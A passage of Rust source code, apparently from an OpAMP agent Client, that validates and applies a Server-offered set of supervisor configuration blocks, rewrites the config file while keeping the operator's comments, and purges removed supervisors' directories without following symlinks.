//! The Supervisor-set apply (CLT-supervisor-set-and-log-level): what the Client does with a remote
//! configuration offered to its **own** Agent.
//!
//! Only the `[[supervisor]]` blocks of the offered document are read — every other top-level key
//! is ignored, because the rest of `supervisor.toml` is host-local trust and wiring the Server must
//! never write. The one exception is `[logging] level`, which raises the Client's log level for a
//! bounded time and is never written to the file (CLT-supervisor-set-and-log-level). The offered
//! set is validated against the running configuration's globals first; then the Supervisors that
//! left or changed are stopped, the merged document is written to `supervisor.toml` — surgically,
//! so the operator's comments and layout survive — the removed Supervisors' directories are purged
//! (CLT-supervisor-set-and-log-level), and the changed and added Supervisors are started from the
//! file just written. Unchanged Supervisors ride through untouched.

use std::path::Path;

use hivevm_opamp::proto::{AgentRemoteConfig, AgentToServer};
use tracing::{info, instrument, warn, Instrument as _};
use zeroize::Zeroizing;

use crate::config::file::redact_secrets;
use crate::config::{ClientConfig, SupervisorBlock};
use crate::engine::Engine;
use crate::observability::logging::RemoteLevel;
use crate::platform::storage::remove_tomb;
use crate::shutdown::Shutdown;

/// Applies an offered Supervisor set end to end and closes the self-Agent's `APPLYING` →
/// `APPLIED`/`FAILED` lifecycle. Returns the goodbyes of the retired Agents, for the transport
/// to send — the Baseline's `agent_disconnect` is the last message each of them says.
///
/// A failure before anything is stopped (parse, validation, a Client running without a
/// configuration path) applies nothing: the offer is reported `FAILED` and the running set stays
/// in force.
#[instrument(
    name = "config.apply",
    skip_all,
    fields(
        hash = %hex::encode(&offer.config_hash),
        otel.status_code = tracing::field::Empty,
        otel.status_description = tracing::field::Empty,
    )
)]
pub async fn apply(
    engine: &mut Engine,
    config: &mut ClientConfig,
    offer: AgentRemoteConfig,
    shutdown: &Shutdown,
    level: &RemoteLevel,
) -> Vec<AgentToServer> {
    let hash = offer.config_hash.clone();
    // The outcome the Server is told is the outcome the trace carries (CLT-client-measures),
    // including the distinction this module exists to keep: a refusal touched nothing, a failure
    // did.
    let span = tracing::Span::current();
    match apply_inner(engine, config, &offer, shutdown, level).await {
        Ok(goodbyes) => {
            info!("supervisor set applied");
            crate::observability::telemetry::succeeded(&span);
            engine.self_config_applied(hash, Ok(()));
            goodbyes
        }
        Err(Refused(error)) => {
            crate::observability::audit::record(
                &config.state_dir,
                crate::observability::audit::Entry::new("remote_config.refused", "refused")
                    .text("hash", &hex::encode(&hash))
                    .text("reason", &error),
            );
            warn!(error = %error, "refusing the offered supervisor set");
            crate::observability::telemetry::failed(&span, &error);
            engine.self_config_applied(hash, Err(error));
            Vec::new()
        }
        Err(Failed(error, goodbyes)) => {
            warn!(error = %error, "the offered supervisor set failed to apply");
            crate::observability::telemetry::failed(&span, &error);
            engine.self_config_applied(hash, Err(error));
            goodbyes
        }
    }
}

use ApplyError::{Failed, Refused};

enum ApplyError {
    /// Nothing was touched: the running set stays in force.
    Refused(String),
    /// The apply began — Supervisors were stopped — and then failed; their goodbyes still have
    /// to go out.
    Failed(String, Vec<AgentToServer>),
}

async fn apply_inner(
    engine: &mut Engine,
    config: &mut ClientConfig,
    offer: &AgentRemoteConfig,
    shutdown: &Shutdown,
    level: &RemoteLevel,
) -> Result<Vec<AgentToServer>, ApplyError> {
    let path = config
        .path
        .clone()
        .ok_or_else(|| Refused("this Client runs without a configuration file".to_string()))?;
    let validate = tracing::info_span!("validate").entered();
    let (blocks, tables) = offered_blocks(offer).map_err(Refused)?;
    let offered_level = offered_level(offer).map_err(Refused)?;

    // The merge is: local globals, offered Supervisors. Validate the offered blocks against the
    // running globals exactly as startup would read them — before any running process is touched.
    let mut candidate = config.clone();
    candidate.supervisors = blocks.clone();
    for block in &blocks {
        validate_offered_block(&candidate, block).map_err(Refused)?;
        // Against what runs now: the operator's `[supervisors]` and the running block of the
        // same name decide what a delivered block may bring (CLT-supervisor-set-and-log-level §5
        // and §7).
        crate::supervisor::check_delivered_block(config, block).map_err(Refused)?;
    }
    // What will be written is rendered now, before anything stops, and must read back as exactly
    // the set just checked: what is checked is what is written
    // (CLT-supervisor-set-and-log-level §2).
    let rendered = render_supervisors(&path, tables)
        .and_then(|text| reads_back_as(&text, &blocks).map(|()| text))
        .map_err(Refused)?;
    drop(validate);
    // Accepted, so its level applies now: the log of the apply itself is at the offered level
    // (CLT-supervisor-set-and-log-level §37 and §38).
    level.apply(
        offered_level,
        std::time::Duration::from_secs(config.logging.remote_level_secs),
        &config.state_dir,
    );

    let Plan {
        stopping,
        starting,
        removed,
    } = plan(&config.supervisors, &blocks);

    // A removed Supervisor is uninstalled (CLT-supervisor-set-and-log-level) — its adapter answers
    // before the purge below — while a changed one is only stopped and restarts under its name.
    let goodbyes = engine
        .retire_supervisors(&stopping, &removed)
        .instrument(tracing::info_span!(
            "stop",
            stopping = stopping.len(),
            removed = removed.len()
        ))
        .await;

    // Stopped, so the write comes next: a crash between the two restarts into the old file, one
    // after it into the new one — both build exactly what the file says, so both converge.
    let write = tracing::info_span!("write", path = %path.display()).entered();
    let source = match replace_file(&path, rendered) {
        Ok(source) => source,
        Err(e) => {
            // The old file still stands, so the old set is what this Client must run: bring the
            // stopped Supervisors back rather than leave them down with the file still naming
            // them.
            let error = format!("cannot write {}: {e}", path.display());
            restart_stopped(engine, config, &stopping, shutdown);
            return Err(Failed(error, goodbyes));
        }
    };

    // Written: the file no longer names the removed Supervisors, so their directories go with
    // them (CLT-supervisor-set-and-log-level) — program, packages, configuration, identity. The
    // changed blocks in `stopping` restart under their names and keep theirs.
    drop(write);
    {
        let purge = tracing::info_span!("purge", removed = removed.len());
        // Moved aside first, so nothing that goes on removing from them reaches a Supervisor added
        // again under the same name. What the process account wrote and the Client cannot remove
        // goes next, through the second service (CLT-service-accounts-sysusers-network §20); the
        // Client then deletes the
        // rest.
        let tombs = purge.in_scope(|| entomb(config, &removed));
        release_removed(engine.plugins().as_deref(), &tombs)
            .instrument(purge.clone())
            .await;
        let _purge = purge.entered();
        bury(&tombs);
    }

    config.supervisors = blocks;
    let redacted = redact_secrets(&source);
    config.source = Some(redacted.clone());
    engine.set_self_effective_config(redacted);

    let mut errors = Vec::new();
    let _start = tracing::info_span!("start", starting = starting.len()).entered();
    for name in starting {
        let Some(block) = config.supervisors.iter().find(|block| block.name == name) else {
            continue;
        };
        if let Err(e) = start(engine, config, block, shutdown) {
            errors.push(e);
        }
    }
    if errors.is_empty() {
        Ok(goodbyes)
    } else {
        Err(Failed(errors.join("; "), goodbyes))
    }
}

/// What applying an offered set does to the running one (CLT-supervisor-set-and-log-level), by
/// Supervisor name.
#[derive(Debug, PartialEq, Eq)]
struct Plan {
    /// Removed and changed: stopped before the file is written.
    stopping: Vec<String>,
    /// Changed and added: started from the written file.
    starting: Vec<String>,
    /// Absent **by name** from the offered set: their directories are purged. A changed block keeps
    /// its name and is stopped and restarted, not removed, so its directory rides through.
    removed: Vec<String>,
}

/// The apply is a diff, keyed by Supervisor name: removed and changed stop, changed and added
/// start, unchanged ride through — the point of managing the set from the Server.
fn plan(running: &[SupervisorBlock], offered: &[SupervisorBlock]) -> Plan {
    Plan {
        stopping: running
            .iter()
            .filter(|old| {
                offered
                    .iter()
                    .all(|new| new.name != old.name || new != *old)
            })
            .map(|old| old.name.clone())
            .collect(),
        starting: offered
            .iter()
            .filter(|new| running.iter().all(|old| old != *new))
            .map(|new| new.name.clone())
            .collect(),
        removed: running
            .iter()
            .filter(|old| offered.iter().all(|new| new.name != old.name))
            .map(|old| old.name.clone())
            .collect(),
    }
}

/// How the `[[supervisor]]` blocks startup read differ from the stored Supervisor set, by
/// Supervisor name (CLT-supervisor-set-and-log-level §17).
#[derive(Debug, Default, PartialEq, Eq)]
struct LocalEdits {
    /// In both, with a different block.
    changed: Vec<String>,
    /// In the file only.
    added: Vec<String>,
    /// In the stored set only.
    gone: Vec<String>,
}

fn local_edits(running: &[SupervisorBlock], stored: &[SupervisorBlock]) -> LocalEdits {
    let names = |blocks: &[SupervisorBlock], keep: &dyn Fn(&SupervisorBlock) -> bool| {
        blocks
            .iter()
            .filter(|block| keep(block))
            .map(|block| block.name.clone())
            .collect()
    };
    let unnamed_in = |blocks: &[SupervisorBlock], block: &SupervisorBlock| {
        blocks.iter().all(|other| other.name != block.name)
    };
    LocalEdits {
        changed: names(running, &|block| {
            stored
                .iter()
                .any(|other| other.name == block.name && other != block)
        }),
        added: names(running, &|block| unnamed_in(stored, block)),
        gone: names(stored, &|block| unnamed_in(running, block)),
    }
}

/// Whether the Supervisor set stored for the Client's own Agent still holds at start: whether the
/// `[[supervisor]]` blocks startup read equal its blocks (CLT-supervisor-set-and-log-level
/// §16). The comparison is of the parsed blocks, so a comment or a reformatted file is no
/// difference, and neither is their order.
///
/// A difference is logged, naming each Supervisor whose block differs, was added or is gone. The
/// Client then runs the file's blocks and reports no status for the stored set, so the Server's
/// next offer is applied (CLT-supervisor-set-and-log-level §17 to §19). A stored set that no
/// longer parses is a difference too: nothing says the file runs it. Either is on the audit
/// record of `state_dir` (SEC-audit-records-chained §18).
pub(crate) fn stored_set_holds(
    state_dir: &Path,
    running: &[SupervisorBlock],
    stored: &AgentRemoteConfig,
) -> bool {
    let hash = hex::encode(&stored.config_hash);
    let edited = |entry: crate::observability::audit::Entry| {
        crate::observability::audit::record(state_dir, entry.text("hash", &hash));
    };
    let blocks = match offered_blocks(stored) {
        Ok((blocks, _)) => blocks,
        Err(error) => {
            edited(
                crate::observability::audit::Entry::new("supervisor_set.edited", "found")
                    .text("reason", &format!("the stored set does not parse: {error}")),
            );
            warn!(
                hash = %hash,
                error = %error,
                "the stored supervisor set does not parse; it is not reported as applied, and the \
                 Server's next offer is applied"
            );
            return false;
        }
    };
    let edits = local_edits(running, &blocks);
    if edits == LocalEdits::default() {
        return true;
    }
    edited(
        crate::observability::audit::Entry::new("supervisor_set.edited", "found")
            .text("changed", &edits.changed.join(","))
            .text("added", &edits.added.join(","))
            .text("gone", &edits.gone.join(",")),
    );
    warn!(
        hash = %hash,
        changed = ?edits.changed,
        added = ?edits.added,
        gone = ?edits.gone,
        "the [[supervisor]] blocks in supervisor.toml differ from the supervisor set the Server \
         sent last; the blocks of the file run until the Server answers, and its next offer \
         rewrites them"
    );
    false
}

/// A fresh tombstone name for the directory of the Supervisor `supervisor`:
/// `.purge-<supervisor>-<nonce>`, the nonce in lowercase hexadecimal: the nanoseconds since the
/// Unix epoch, 16 digits at least, then a counter ([`crate::config::TOMBSTONE_NONCE`]).
pub(crate) fn tombstone_name(supervisor: &str) -> String {
    static NEXT: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |since| since.as_nanos());
    let next = NEXT.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    format!(
        "{}{supervisor}-{nanos:016x}{next:x}",
        crate::config::TOMBSTONE
    )
}

/// The name a tombstone is filled under, for its tombstone name `tomb`: the same nonce under
/// [`crate::config::BURYING`].
pub(crate) fn burying_name(tomb: &str) -> String {
    format!(
        "{}{}",
        crate::config::BURYING,
        &tomb[crate::config::TOMBSTONE.len()..]
    )
}

/// The tombstone name of a tombstone filled under `burying`, which [`crate::config::burying_of`]
/// holds for.
pub(crate) fn tombstone_of_burying(burying: &str) -> String {
    format!(
        "{}{}",
        crate::config::TOMBSTONE,
        &burying[crate::config::BURYING.len()..]
    )
}

/// A removed Supervisor's directory, moved aside to a tombstone beneath the Supervisors' root
/// before it is purged ([`tombstone_name`]).
#[derive(Debug)]
struct Tomb {
    supervisor: String,
    path: std::path::PathBuf,
}

/// What [`move_aside`] found where a removed Supervisor's directory was.
enum Aside {
    /// Nothing: a block that failed to start owns no directory yet, and purged is what it is.
    Nothing,
    /// A link, which is removed as a link and never followed
    /// (CLT-supervisor-set-and-log-level §13).
    Link,
    /// The directory, now under this tombstone name.
    Moved(String),
}

/// Moves each removed Supervisor's directory aside, beneath the Supervisors' root, to a tombstone
/// name no Supervisor can carry, so that whatever goes on removing from it after the purge gave up
/// — the second service, past the purge's deadline — never reaches a Supervisor added again under
/// the same name, which gets a fresh directory (PKG-versions-high-water-mark-floor §13). A link
/// where a directory should be is removed, never followed (CLT-supervisor-set-and-log-level §13).
/// What cannot be moved is a warning, and stays an orphan (CLT-supervisor-set-and-log-level §14).
/// The tombstones earlier purges could not delete go with them: their names record that the Client
/// meant to remove them (CLT-service-accounts-sysusers-network §25), and no other
/// orphan is taken.
fn entomb(config: &ClientConfig, removed: &[String]) -> Vec<Tomb> {
    if removed.is_empty() {
        return Vec::new();
    }
    let root = config.supervisors_root();
    let mut tombs = tombstones(&root);
    for name in removed {
        let dir = config.supervisor_dir(name);
        match move_aside(&root, name) {
            Ok(Aside::Nothing) => {}
            Ok(Aside::Link) => {
                warn!(supervisor = %name, path = %dir.display(), "refusing to purge through a symlink; removed the link only");
            }
            Ok(Aside::Moved(tomb)) => tombs.push(Tomb {
                supervisor: name.clone(),
                path: root.join(tomb),
            }),
            Err(e) => {
                warn!(supervisor = %name, path = %dir.display(), error = %e, "cannot purge the removed supervisor's directory");
            }
        }
    }
    tombs
}

/// The tombstones beneath `root`: each directory whose name [`crate::config::tombstone_of`] holds
/// for one, and nothing else — no other orphan, and no link of such a name.
fn tombstones(root: &Path) -> Vec<Tomb> {
    std::fs::read_dir(root)
        .into_iter()
        .flatten()
        .flatten()
        .filter_map(|entry| {
            let name = entry.file_name();
            let supervisor = crate::config::tombstone_of(name.to_str()?)?.to_string();
            entry.file_type().ok()?.is_dir().then(|| Tomb {
                supervisor,
                path: entry.path(),
            })
        })
        .collect()
}

/// Removes again the tombstones beneath `root` that earlier purges could not delete, the way a
/// purge removes its own (CLT-service-accounts-sysusers-network §25): what the process account
/// wrote through `plugins` —
/// the second service, within the purge's deadline, reaching it included — and the rest by the
/// Client. It runs beside the start and never holds it up
/// (CLT-service-accounts-sysusers-network §17): the work is
/// spawned, and tried once. A tombstone that is still not gone — the second service was not
/// reached, or a file will not delete — is a warning, and the next start or purge tries it once
/// more. No other orphan is touched (CLT-service-accounts-sysusers-network §25).
///
/// A tombstone an uninstall was still filling when the Client stopped takes its tombstone name
/// first, and goes with them (PKG-uninstall-explicit-until-put-back §9). `reaped` hears the outcome
/// of each, by the name of its Supervisor, on the blocking thread that deleted it: it may read
/// the disk.
pub(crate) fn reap_tombstones(
    root: &Path,
    plugins: std::sync::Arc<dyn crate::supervisor::ports::PluginRegistry>,
    reaped: impl Fn(&str, Result<(), String>) + Send + 'static,
) {
    finish_burials(root);
    let tombs = tombstones(root);
    if tombs.is_empty() {
        return;
    }
    tokio::spawn(async move {
        release_removed(Some(&*plugins), &tombs).await;
        let _ = tokio::task::spawn_blocking(move || {
            let outcomes = bury(&tombs);
            for (tomb, outcome) in tombs.iter().zip(outcomes) {
                reaped(&tomb.supervisor, outcome);
            }
        })
        .await;
    });
}

/// Gives each tombstone an uninstall was filling beneath `root` its tombstone name
/// ([`crate::config::BURYING`]): a start runs no uninstall yet, so none is still being filled.
fn finish_burials(root: &Path) {
    for entry in std::fs::read_dir(root).into_iter().flatten().flatten() {
        let Some(name) = entry.file_name().to_str().map(str::to_string) else {
            continue;
        };
        if crate::config::burying_of(&name).is_none()
            || !entry.file_type().is_ok_and(|kind| kind.is_dir())
        {
            continue;
        }
        let tomb = tombstone_of_burying(&name);
        if let Err(e) = std::fs::rename(entry.path(), root.join(&tomb)) {
            warn!(path = %entry.path().display(), error = %e, "cannot name the tombstone an uninstall left");
        }
    }
}

/// Moves the directory `name` beneath `root` aside to a fresh tombstone name, through the root's
/// own handle: neither the entry nor anything beneath the root is followed as a link. So no
/// directory whose resolved path lies outside the root is reached at all, and none is moved or
/// removed (CLT-supervisor-set-and-log-level §13): the entry is the root's own, and its tombstone
/// stays beside it.
#[cfg(unix)]
fn move_aside(root: &Path, name: &str) -> std::io::Result<Aside> {
    use crate::platform::storage::handle;
    use std::os::fd::AsRawFd as _;
    let at = match handle::open_beneath(
        root,
        root,
        hivevm_nofollow::at::DIRECTORY,
        None,
        handle::own(),
    ) {
        Ok(at) => at,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(Aside::Nothing),
        Err(e) => return Err(e),
    };
    let entry = std::ffi::CString::new(name)?;
    let st = match hivevm_nofollow::at::lstat(at.as_raw_fd(), &entry) {
        Ok(st) => st,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(Aside::Nothing),
        Err(e) => return Err(e.into()),
    };
    if handle::is(&st, libc::S_IFLNK) {
        hivevm_nofollow::at::unlink(at.as_raw_fd(), &entry)?;
        return Ok(Aside::Link);
    }
    if !handle::is(&st, libc::S_IFDIR) {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            "not a directory",
        ));
    }
    loop {
        let tomb = tombstone_name(name);
        let tomb_entry = std::ffi::CString::new(tomb.as_str())?;
        match hivevm_nofollow::at::lstat(at.as_raw_fd(), &tomb_entry) {
            Ok(_) => continue,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
            Err(e) => return Err(e.into()),
        }
        hivevm_nofollow::at::rename(at.as_raw_fd(), &entry, at.as_raw_fd(), &tomb_entry)?;
        return Ok(Aside::Moved(tomb));
    }
}

/// Moves the directory `name` beneath `root` aside to a fresh tombstone name; a link is removed,
/// and a directory whose resolved path lies outside the root is left alone
/// (CLT-supervisor-set-and-log-level §13).
#[cfg(not(unix))]
fn move_aside(root: &Path, name: &str) -> std::io::Result<Aside> {
    let dir = root.join(name);
    let meta = match std::fs::symlink_metadata(&dir) {
        Ok(meta) => meta,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(Aside::Nothing),
        Err(e) => return Err(e),
    };
    if meta.file_type().is_symlink() {
        std::fs::remove_file(&dir)?;
        return Ok(Aside::Link);
    }
    if let (Ok(root), Ok(resolved)) = (root.canonicalize(), dir.canonicalize()) {
        if !resolved.starts_with(root) {
            return Err(std::io::Error::new(
                std::io::ErrorKind::InvalidInput,
                "the resolved path is outside the supervisors directory",
            ));
        }
    }
    loop {
        let tomb = tombstone_name(name);
        if std::fs::symlink_metadata(root.join(&tomb)).is_ok() {
            continue;
        }
        std::fs::rename(&dir, root.join(&tomb))?;
        return Ok(Aside::Moved(tomb));
    }
}

/// Asks `plugins` — the second service, where a process account is registered — to remove what
/// the Managed Processes wrote in each tomb and the Client cannot remove itself
/// (CLT-service-accounts-sysusers-network §20). What is left is a warning, and the purge leaves it
/// an orphan (CLT-supervisor-set-and-log-level §14).
async fn release_removed(
    plugins: Option<&dyn crate::supervisor::ports::PluginRegistry>,
    tombs: &[Tomb],
) {
    let Some(plugins) = plugins else {
        return;
    };
    if tombs.is_empty() {
        return;
    }
    let asked: Vec<_> = tombs
        .iter()
        .map(|tomb| (tomb.supervisor.clone(), tomb.path.clone()))
        .collect();
    let answers = plugins.purge(&asked).await;
    for ((name, dir), answer) in asked.iter().zip(answers) {
        if let Err(e) = answer {
            warn!(supervisor = %name, path = %dir.display(), error = %e, "cannot remove what the removed supervisor's processes wrote; the purge leaves it");
        }
    }
}

/// Deletes each tomb whole — program, packages, configuration, and the `instance-uid` whose Agent
/// has already said its goodbye (CLT-supervisor-set-and-log-level). It does not touch
/// `<state_dir>/package-high-water.json` (PKG-versions-high-water-mark-floor §13): whatever a
/// re-added Supervisor installs, under the same name or another, is held to the mark of its Agent
/// type. Runs only after the rewritten `supervisor.toml` no longer names the Supervisor: a failed
/// write restarts the stopped set from the old file, which needs the data intact. A directory that
/// will not delete is a warning, never a `FAILED` apply — the set the Server asked for is running;
/// the tombstone left is reported and removed again at the next start and with the next purge
/// (CLT-supervisor-set-and-log-level §14, CLT-service-accounts-sysusers-network §25).
///
/// Answers the outcome of each tomb, in the order of `tombs`: one already gone is deleted.
fn bury(tombs: &[Tomb]) -> Vec<Result<(), String>> {
    tombs
        .iter()
        .map(|tomb| match remove_tomb(&tomb.path) {
            Ok(()) => {
                info!(supervisor = %tomb.supervisor, path = %tomb.path.display(), "removed supervisor purged");
                Ok(())
            }
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(()),
            Err(e) => {
                warn!(
                    supervisor = %tomb.supervisor,
                    path = %tomb.path.display(),
                    error = %e,
                    "cannot purge the removed supervisor's directory; the next start or purge \
                     removes it again"
                );
                Err(format!("cannot delete {}: {e}", tomb.path.display()))
            }
        })
        .collect()
}

/// Brings the Supervisors a failed apply had stopped back up from the still-standing old
/// configuration. A Supervisor that will not start again is a log line — the apply already
/// failed, and its status carries the error that matters.
fn restart_stopped(
    engine: &mut Engine,
    config: &ClientConfig,
    stopped: &[String],
    shutdown: &Shutdown,
) {
    for block in config
        .supervisors
        .iter()
        .filter(|block| stopped.contains(&block.name))
    {
        if let Err(e) = start(engine, config, block, shutdown) {
            warn!(supervisor = %block.name, error = %e, "cannot restart after a failed apply");
        }
    }
}

/// Starts one Supervisor block as the Engine's next Agent.
fn start(
    engine: &mut Engine,
    config: &ClientConfig,
    block: &SupervisorBlock,
    shutdown: &Shutdown,
) -> Result<(), String> {
    let index = engine.next_index();
    // The plugins the startup started its Supervisors with, so this one starts its Managed
    // Process the same way (CLT-service-accounts-sysusers-network §18). An Engine without them is
    // not told who starts a
    // program, and guessing the Client itself would start one outside the process account.
    let plugins = engine.plugins().ok_or_else(|| {
        format!(
            "supervisor {:?}: this Client was not told who starts its programs",
            block.name
        )
    })?;
    // The marks the startup read, so a re-added Supervisor is held to its type's mark
    // (PKG-versions-high-water-mark-floor §13). An Engine built without them reads them from
    // `state_dir` now.
    let marks = match engine.high_water() {
        Some(marks) => marks,
        None => {
            let marks: std::sync::Arc<dyn crate::supervisor::ports::HighWaterMarks> =
                std::sync::Arc::new(crate::platform::storage::HighWaterFile::open(
                    &config.state_dir,
                ));
            engine.set_high_water(marks.clone());
            marks
        }
    };
    let agent = crate::supervisor::start_supervisor(
        config,
        block,
        index,
        &engine.events_handle(),
        shutdown,
        &marks,
        &*plugins,
    )?;
    engine.add_supervisor(agent);
    Ok(())
}

/// Reads the offered Supervisor set out of the composed config map
/// (CLT-supervisor-set-and-log-level): every entry is parsed as TOML, the union of their
/// `[[supervisor]]` blocks is the set, and every other top-level key is ignored — the boundary is
/// enforced by what the Client takes. Returns the parsed blocks beside their verbatim tables, which
/// is what the write puts into `supervisor.toml` so the offered text survives as written.
///
/// # Errors
/// Returns an error for entry names no host can store as files of their own, an entry that is not
/// TOML, a `supervisor` key that is not an array of tables, a block the startup parser would
/// refuse, or a duplicate Supervisor name — a genuine ambiguity inside the accepted scope.
pub fn offered_blocks(
    offer: &AgentRemoteConfig,
) -> Result<(Vec<SupervisorBlock>, Vec<toml_edit::Table>), String> {
    let map = offer
        .config
        .as_ref()
        .map(|c| &c.config_map)
        .ok_or_else(|| "the offer carries no configuration".to_string())?;
    // The set is stored as entry files once it applied; an entry no host can store is refused now,
    // before anything stops.
    crate::platform::storage::check_entry_names(offer)?;
    // Entries in name order: the composed map is unordered on the wire, and the written file
    // should not depend on iteration luck.
    let mut entries: Vec<(&String, &hivevm_opamp::proto::AgentConfigObject)> = map.iter().collect();
    entries.sort_by_key(|(name, _)| name.as_str());

    let mut blocks = Vec::new();
    let mut tables = Vec::new();
    for (entry, file) in entries {
        let text = std::str::from_utf8(&file.body)
            .map_err(|_| format!("entry {entry:?} is not UTF-8 text"))?;
        // Parsed twice on purpose: serde carries the blocks through the same strict
        // `SupervisorBlock` parse the startup loader uses, and `toml_edit` carries their
        // verbatim text — comments included — into the rewritten file. Same parser family, same
        // text, so the two block lists align by position.
        let mut parsed: toml::Table =
            toml::from_str(text).map_err(|e| format!("entry {entry:?} is not TOML: {e}"))?;
        let doc: toml_edit::DocumentMut = text
            .parse()
            .map_err(|e| format!("entry {entry:?} is not TOML: {e}"))?;
        let Some(value) = parsed.remove("supervisor") else {
            // An entry without blocks contributes nothing — with every entry like this, the
            // offered set is empty and the apply stops every Supervisor.
            continue;
        };
        let toml::Value::Array(values) = value else {
            return Err(format!(
                "entry {entry:?}: `supervisor` must be an array of tables"
            ));
        };
        let verbatim = doc
            .get("supervisor")
            .and_then(supervisor_tables)
            .filter(|tables| tables.len() == values.len())
            .ok_or_else(|| format!("entry {entry:?}: `supervisor` must be an array of tables"))?;
        for (value, table) in values.into_iter().zip(verbatim) {
            let toml::Value::Table(raw) = value else {
                return Err(format!(
                    "entry {entry:?}: `supervisor` must be an array of tables"
                ));
            };
            let block =
                SupervisorBlock::try_from(raw).map_err(|e| format!("entry {entry:?}: {e}"))?;
            if blocks
                .iter()
                .any(|b: &SupervisorBlock| b.name == block.name)
            {
                return Err(format!(
                    "entry {entry:?}: duplicate supervisor name {:?}",
                    block.name
                ));
            }
            blocks.push(block);
            tables.push(table);
        }
    }
    Ok((blocks, tables))
}

/// The log level an offer raises, from the `[logging]` table of its entries
/// (CLT-supervisor-set-and-log-level §36). Every other key of `[logging]` is ignored.
///
/// # Errors
/// Returns an error for a `[logging]` that is not a table, a level that is not one of
/// [`crate::observability::logging::LEVELS`], or a level in more than one entry.
fn offered_level(offer: &AgentRemoteConfig) -> Result<Option<&'static str>, String> {
    let Some(map) = offer.config.as_ref().map(|c| &c.config_map) else {
        return Ok(None);
    };
    let mut found: Option<(&str, &'static str)> = None;
    let mut entries: Vec<_> = map.iter().collect();
    entries.sort_by_key(|(name, _)| name.as_str());
    for (entry, file) in entries {
        let text = std::str::from_utf8(&file.body)
            .map_err(|_| format!("entry {entry:?} is not UTF-8 text"))?;
        let parsed: toml::Table =
            toml::from_str(text).map_err(|e| format!("entry {entry:?} is not TOML: {e}"))?;
        let Some(logging) = parsed.get("logging") else {
            continue;
        };
        let toml::Value::Table(logging) = logging else {
            return Err(format!("entry {entry:?}: `logging` must be a table"));
        };
        let Some(value) = logging.get("level") else {
            continue;
        };
        let level = crate::observability::logging::LEVELS
            .into_iter()
            .find(|known| value.as_str() == Some(known))
            .ok_or_else(|| {
                format!(
                    "entry {entry:?}: [logging] level {value} is not one of {}",
                    crate::observability::logging::LEVELS.join(", ")
                )
            })?;
        if let Some((first, _)) = found {
            return Err(format!(
                "entries {first:?} and {entry:?} both carry a [logging] level"
            ));
        }
        found = Some((entry, level));
    }
    Ok(found.map(|(_, level)| level))
}

/// Validates one offered `[[supervisor]]` block before any running process is touched: the startup
/// loader's own checks (block schema, program-path resolution, ports, timeouts —
/// CLT-supervisor-set-and-log-level §2), and then the delivery-path constraint of
/// CLT-supervisor-set-and-log-level.
///
/// A Server-delivered block may name only a program **this Client owns** — a bare file name, whose
/// program lives in a directory this Client created and updates from signature-verified packages
/// (CLT-supervisor-set-and-log-level). Letting the Server spawn a program on the machine would be
/// arbitrary code execution that never passes through package signing.
///
/// That rule **cannot fire** (CLT-supervisor-set-and-log-level): no block naming a program on the
/// machine parses at all, from any principal, so every block reaching here already satisfies it.
/// The check stays as defence in depth against a future shape nobody has thought of yet — deleting
/// a guard because it currently cannot trigger is how it comes back — and `resolve_block_program`
/// below is what enforces it in fact.
fn validate_offered_block(config: &ClientConfig, block: &SupervisorBlock) -> Result<(), String> {
    crate::supervisor::validate_block(config, block)?;
    crate::supervisor::resolve_block_program(config, block)?;
    Ok(())
}

/// The `[[supervisor]]` blocks of one parsed entry, whichever TOML spelling carried them —
/// an array of tables, or an inline array of inline tables. `None` when the key is neither.
fn supervisor_tables(item: &toml_edit::Item) -> Option<Vec<toml_edit::Table>> {
    match item {
        toml_edit::Item::ArrayOfTables(tables) => Some(tables.iter().cloned().collect()),
        toml_edit::Item::Value(toml_edit::Value::Array(array)) => array
            .iter()
            .map(|value| match value {
                toml_edit::Value::InlineTable(inline) => Some(inline.clone().into_table()),
                _ => None,
            })
            .collect(),
        _ => None,
    }
}

/// Replaces the `[[supervisor]]` blocks of `supervisor.toml` with the offered ones and leaves every
/// other line of the file exactly as the operator wrote it — comments, ordering, formatting
/// (CLT-supervisor-set-and-log-level). A file that does not exist yet is created; the write goes
/// through a sibling temporary file so a crash never leaves a half-written configuration. Returns
/// the new text.
#[cfg(test)]
fn write_supervisors(
    path: &Path,
    tables: Vec<toml_edit::Table>,
) -> Result<Zeroizing<String>, String> {
    replace_file(path, render_supervisors(path, tables)?)
}

/// The file with its `[[supervisor]]` array replaced by `tables`, everything else as it was.
///
/// Every delivered table keeps the position it had in its own entry, and `toml_edit` writes tables
/// in position order across the whole document — so tables from two entries would interleave, and
/// a sub-table such as `[supervisor.env]` would land under another block's header. Each table and
/// its sub-tables are therefore renumbered in array order, after everything the file already has.
///
/// The file may hold `[packages] archive_key`, so the text read and the text rendered are held in
/// buffers wiped when they are dropped; what `toml_edit` keeps while it edits is its own
/// (SEC-client-secrets-kept-close).
fn render_supervisors(
    path: &Path,
    tables: Vec<toml_edit::Table>,
) -> Result<Zeroizing<String>, String> {
    let text = match std::fs::read_to_string(path) {
        Ok(text) => Zeroizing::new(text),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Zeroizing::default(),
        Err(e) => return Err(format!("cannot read the current file: {e}")),
    };
    let mut doc: toml_edit::DocumentMut = text
        .parse()
        .map_err(|e| format!("the current file is not TOML: {e}"))?;
    doc.remove("supervisor");
    if !tables.is_empty() {
        let mut next = last_position(doc.as_table()) + 1;
        let mut array = toml_edit::ArrayOfTables::new();
        for mut table in tables {
            renumber(&mut table, &mut next);
            array.push(table);
        }
        doc.insert("supervisor", toml_edit::Item::ArrayOfTables(array));
    }
    Ok(Zeroizing::new(doc.to_string()))
}

/// The highest position any table of `table` holds, itself included.
fn last_position(table: &toml_edit::Table) -> isize {
    let mut last = table.position().unwrap_or(0);
    for (_, item) in table.iter() {
        match item {
            toml_edit::Item::Table(inner) => last = last.max(last_position(inner)),
            toml_edit::Item::ArrayOfTables(array) => {
                for inner in array.iter() {
                    last = last.max(last_position(inner));
                }
